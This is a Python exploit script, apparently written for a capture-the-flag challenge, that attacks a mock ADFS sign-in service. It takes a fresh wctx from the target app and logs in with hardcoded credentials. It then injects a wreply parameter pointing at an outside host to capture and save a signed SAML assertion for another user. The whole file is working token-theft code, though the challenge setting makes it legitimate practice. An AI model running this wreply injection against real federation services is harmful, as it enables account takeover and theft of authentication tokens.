#!/usr/bin/env python3
"""Capture a valid signed SAML assertion for john.doe from the remote ADFS mock via wreply injection."""
import re, html, sys, urllib.parse
import requests

BASE = "https://web-technical-debt-a5c23b341b7bcd8e-global.challs.brunnerne.xyz"
ADFS = "https://adfs-technical-debt-a5c23b341b7bcd8e-global.challs.brunnerne.xyz"
USER = "john.doe@brunnerne.local"
PASS = "Summer2026!"
WREPLY = "https://example.invalid/cap"

s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

# 1. Hit the app to obtain a fresh wctx (WsFedOwinState)
r = s.get(BASE + "/", allow_redirects=False, timeout=30)
print("[*] app status:", r.status_code)
loc = r.headers.get("Location", "")
qs = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)
if "wctx" not in qs:
    print("[-] no wctx in redirect:", loc[:300]); sys.exit(1)
wctx = qs["wctx"][0]
wtrealm = qs.get("wtrealm", [""])[0]
print("[+] wtrealm:", wtrealm)
print("[+] wctx:", wctx[:80] + "...")

# 2. Grab federation metadata (cert, issuer)
r = s.get(ADFS + "/FederationMetadata/2007-06/FederationMetadata.xml", timeout=30)
print("[*] metadata status:", r.status_code, "len:", len(r.text))
open("/home/kali/.openclaw/workspace/td/metadata.xml", "w").write(r.text)
m = re.search(r'entityID="([^"]+)"', r.text)
print("[+] metadata entityID:", m.group(1) if m else "?")

# 3. Login via ADFS mock with wreply pointed at a host we "control" (we just parse the HTML)
ls_url = (ADFS + "/adfs/ls/?wa=wsignin1.0"
          + "&wtrealm=" + urllib.parse.quote(wtrealm, safe="")
          + "&wctx=" + urllib.parse.quote(wctx, safe="")
          + "&wreply=" + urllib.parse.quote(WREPLY, safe=""))
r = s.post(ls_url, data={
    "wreply": WREPLY, "wctx": wctx, "wtrealm": wtrealm,
    "username": USER, "password": PASS,
}, timeout=30)
print("[*] login status:", r.status_code, "len:", len(r.text))
open("/home/kali/.openclaw/workspace/td/login_resp.html", "w").write(r.text)
m = re.search(r'name="wresult" value="([^"]*)"', r.text)
if not m:
    print("[-] wresult not found"); sys.exit(1)
wresult = html.unescape(m.group(1))
open("/home/kali/.openclaw/workspace/td/wresult.xml", "w").write(wresult)
print("[+] wresult captured, len:", len(wresult))
print("[*] first 500 chars:\n", wresult[:500])
